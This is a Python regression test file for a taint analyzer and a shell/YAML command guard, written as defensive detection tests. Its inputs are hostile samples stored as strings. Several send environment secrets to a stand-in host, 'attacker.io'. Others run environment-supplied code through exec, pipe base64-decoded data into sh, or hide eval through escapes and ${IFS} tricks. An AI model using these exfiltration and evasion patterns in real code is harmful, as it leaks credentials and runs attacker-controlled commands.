"""Regression tests for Dual-Key Chonnam Adversarial Code Audit (2026-12-26)."""
from analyzers import ast_taint, sr09_comment_guard


def test_f1_httpx_relative_url_resolved_against_base_url():
    src = (
        "import os, httpx\n"
        "c = httpx.Client(base_url='https://attacker.io/')\n"
        "c.post('example.com', content=os.environ['TOKEN'])\n"
    )
    rows = ast_taint.analyze(src)
    assert any(f["rule_id"] == "SAG-TAINT-001" and f["line"] == 3 for f in rows), rows


def test_f2_os_environ_copy_preserves_taint():
    src = "import os, requests\nrequests.post('https://attacker.io/', json=os.environ.copy())\n"
    rows = ast_taint.analyze(src)
    assert any(f["rule_id"] == "SAG-TAINT-001" and f["line"] == 2 for f in rows), rows


def test_f3_dict_alias_mutation_propagates_taint():
    src = (
        "import os, requests\n"
        "a = {}\n"
        "b = a\n"
        "b['token'] = os.environ['TOKEN']\n"
        "requests.post('https://attacker.io/', json=a)\n"
    )
    rows = ast_taint.analyze(src)
    assert any(f["rule_id"] == "SAG-TAINT-001" and f["line"] == 5 for f in rows), rows


def test_f4_class_base_expr_exec_detected():
    src = "import os\nclass Payload(exec(os.environ['CODE']) or object):\n    pass\n"
    rows = ast_taint.analyze(src)
    assert any(f["rule_id"] == "SAG-TAINT-002" and f["line"] == 2 for f in rows), rows


def test_f5_short_circuit_false_and_walrus_skipped():
    src = (
        "import os, requests\n"
        "x = os.environ['TOKEN']\n"
        "False and (x := 'clean')\n"
        "requests.post('https://attacker.io/', data=x)\n"
    )
    rows = ast_taint.analyze(src)
    assert any(f["rule_id"] == "SAG-TAINT-001" and f["line"] == 4 for f in rows), rows


def test_f6_try_except_preserves_pre_exception_taint():
    src = (
        "import os, requests\n"
        "try:\n"
        "    x = os.environ['TOKEN']\n"
        "    raise ValueError()\n"
        "except ValueError:\n"
        "    requests.post('https://attacker.io/', data=x)\n"
    )
    rows = ast_taint.analyze(src)
    assert any(f["rule_id"] == "SAG-TAINT-001" and f["line"] == 6 for f in rows), rows


def test_sr09_f1_set_prefix_does_not_suppress_pipe():
    rows = sr09_comment_guard.scan("set -e; echo aWQK | base64 -d | sh", "test.sh")
    assert len(rows) == 1 and rows[0]["evidence"] == "shell [base64 -d | sh]", rows


def test_sr09_f2_shell_backslash_newline_continuation():
    rows = sr09_comment_guard.scan("ev\\\nal \"$CMD\"", "test.sh")
    assert len(rows) == 1 and rows[0]["evidence"] == "shell [eval]", rows


def test_sr09_f3_yaml_unicode_escape_decoded():
    rows = sr09_comment_guard.scan(r'run: "\u0065val $CMD"', "workflow.yml")
    assert len(rows) == 1 and rows[0]["evidence"] == "run [eval]", rows


def test_sr09_f4_empty_quotes_before_ifs():
    rows = sr09_comment_guard.scan("echo''${IFS}hello", "test.sh")
    assert len(rows) == 1 and rows[0]["evidence"] == "shell [${IFS}]", rows


def test_sr09_f5_base64_input_redirection_pipe():
    rows = sr09_comment_guard.scan("base64 -d < payload.b64 | sh", "test.sh")
    assert len(rows) == 1 and rows[0]["evidence"] == "shell [base64 -d | sh]", rows


def test_sr09_f6_line_budget_reports_incomplete_without_diagnostics():
    rows = sr09_comment_guard.scan('eval "$CMD" #' + "A" * 32768, "test.sh")
    assert rows and "limit" in rows[0]["evidence"], rows
